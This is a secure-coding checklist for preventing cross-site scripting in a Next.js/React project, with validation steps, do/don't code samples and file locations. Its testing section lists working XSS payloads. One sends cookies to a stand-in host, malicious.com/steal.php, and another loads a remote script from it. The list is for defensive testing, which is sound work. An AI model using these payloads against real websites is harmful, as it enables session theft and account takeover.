# 🔐 XSS Security Checklist for Developers

## Pour Chaque Nouveau Formulaire/API

### Before Development
- [ ] Identify all user input fields
- [ ] Identify all data that will be displayed to users
- [ ] Plan sanitization strategy
- [ ] Determine allowed HTML tags (if any)

### Client-Side Implementation
- [ ] Import `useProductFormValidation` hook
- [ ] Add real-time validation with error display
- [ ] Use `ValidationErrorDisplay` component
- [ ] Test form with common XSS payloads
- [ ] Ensure form doesn't submit invalid data

### Backend Implementation
- [ ] Import validation middleware from `/lib/validation.ts`
- [ ] Call validation function on all POST/PUT requests
- [ ] Check validation result before database insert
- [ ] Return detailed error messages to client
- [ ] Log validation failures for monitoring

### Display Implementation
- [ ] Use `SafeHTMLDisplay` for user-generated HTML content
- [ ] Never use `dangerouslySetInnerHTML` without sanitization
- [ ] Test SafeHTML component with problematic content
- [ ] Verify whitelisted tags are sufficient
- [ ] Plan fallback for stripped content

### Testing
- [ ] Test with XSS payload list (see below)
- [ ] Verify client-side validation works
- [ ] Verify backend validation works
- [ ] Verify display sanitization works
- [ ] Check browser console for errors

### Deployment
- [ ] Verify security headers are present
- [ ] Run `npm run lint` to check code quality
- [ ] Review changes with security in mind
- [ ] Document any custom validation rules
- [ ] Monitor for validation errors in production

---

## Common XSS Payloads for Testing

### Script Injection
```html
<script>alert('XSS')</script>
<script src="http://malicious.com/evil.js"></script>
<script>document.location='http://malicious.com/steal.php?c='+document.cookie</script>
```

### Event Handlers
```html
<img src=x onerror="alert('XSS')">
<body onload="alert('XSS')">
<input onfocus="alert('XSS')" autofocus>
<svg onload="alert('XSS')">
<iframe onload="alert('XSS')">
```

### JavaScript Protocol
```html
<a href="javascript:alert('XSS')">Click</a>
<form action="javascript:alert('XSS')">
<embed src="javascript:alert('XSS')">
```

### Data Attributes
```html
<div data-x="x" onclick="alert('XSS')">
<svg><animate onbegin="alert('XSS')" attributeName="x" dur="1s">
```

### Style-based
```html
<style>body{background:url("javascript:alert('XSS')")}</style>
<div style="background:url('javascript:alert(\'XSS\')')">
```

### Entity Encoding
```html
&#60;script&#62;alert('XSS')&#60;/script&#62;
&#x3c;script&#x3e;alert('XSS')&#x3c;/script&#x3e;
```

### Mixed Encoding
```html
<img src=x alt="test" title="test" onerror="alert(String.fromCharCode(88,83,83))">
</script><script>alert('XSS')</script>
<iframe src="`javascript:alert('XSS')`">
```

---

## Code Review Checklist

When reviewing code with user input handling:

- [ ] All user input is validated
- [ ] All validation errors are handled
- [ ] No `dangerouslySetInnerHTML` without sanitization
- [ ] SafeHTMLDisplay used for dynamic HTML
- [ ] No string concatenation in HTML
- [ ] No eval() or similar dangerous functions
- [ ] Security headers configured
- [ ] CSRF protection if applicable
- [ ] Rate limiting considered
- [ ] Error messages don't leak sensitive info

---

## Common Mistakes to Avoid

❌ **DON'T:**
```typescript
// ❌ Never use dangerouslySetInnerHTML without sanitization
<div dangerouslySetInnerHTML={{ __html: userInput }} />

// ❌ Never skip validation
if (userInput.length > 0) saveToDatabase(userInput);

// ❌ Never trust user input is already clean
const name = request.body.name; // Could be XSS

// ❌ Never display errors with user input
alert(`Error: ${userInput}`);

// ❌ Never allow arbitrary HTML
<p>{userHTML}</p> // Still vulnerable if userHTML contains tags
```

✅ **DO:**
```typescript
// ✅ Use SafeHTMLDisplay for user HTML
<SafeHTMLDisplay html={userInput} />

// ✅ Always validate input
const { valid, errors, sanitized } = validateProductData(input);
if (!valid) return error(errors);

// ✅ Sanitize before storing
const clean = sanitizeHTML(userInput);
db.insert({ description: clean });

// ✅ Use error display component
<ValidationErrorDisplay errors={errors} field="Name" />

// ✅ Use whitelisted components
<SafeHTMLDisplay 
  html={userHTML} 
  as="article"
  className="prose"
/>
```

---

## Useful Commands

```bash
# Run XSS tests
node xss-test.js

# Run linter with auto-fix
npm run lint -- --fix

# Build and check for errors
npm run build

# Type check
npm run type-check

# Check bundle size
npm run build && npm run analyze
```

---

## File Locations

**Sanitization Utilities:**
- `/src/lib/sanitize.ts` - HTML & text sanitization

**Validation Middleware:**
- `/src/lib/validation.ts` - Data validation & sanitization

**Components:**
- `/src/app/components/SafeHTMLDisplay.tsx` - Safe HTML display
- `/src/app/components/ProductFormValidation.tsx` - Form validation hook

**Configuration:**
- `/src/next.config.js` - Security headers

**Documentation:**
- `/XSS_PREVENTION_REPORT.md` - Detailed report
- `/XSS_USAGE_GUIDE.md` - Usage guide
- `/XSS_IMPLEMENTATION_SUMMARY.md` - Summary

---

## When in Doubt

1. **Ask:** "Could this be an XSS vector?"
2. **Validate:** Apply validation middleware
3. **Sanitize:** Use sanitize utilities
4. **Display:** Use SafeHTMLDisplay component
5. **Test:** Test with XSS payloads
6. **Document:** Document your validation rules

---

## Resources

- DOMPurify: https://github.com/cure53/DOMPurify
- OWASP XSS Prevention: https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html
- Next.js Security: https://nextjs.org/docs/advanced-features/security-headers
- Content Security Policy: https://developer.mozilla.org/en-US/docs/Web/HTTP/CSP

---

## Questions?

Refer to:
1. `XSS_USAGE_GUIDE.md` for implementation examples
2. `XSS_PREVENTION_REPORT.md` for detailed technical info
3. Code comments in `/src/lib/sanitize.ts` and `/src/lib/validation.ts`

---

**Last Updated:** 23 November 2025  
**Status:** Active - Security Team on Alert 🚨
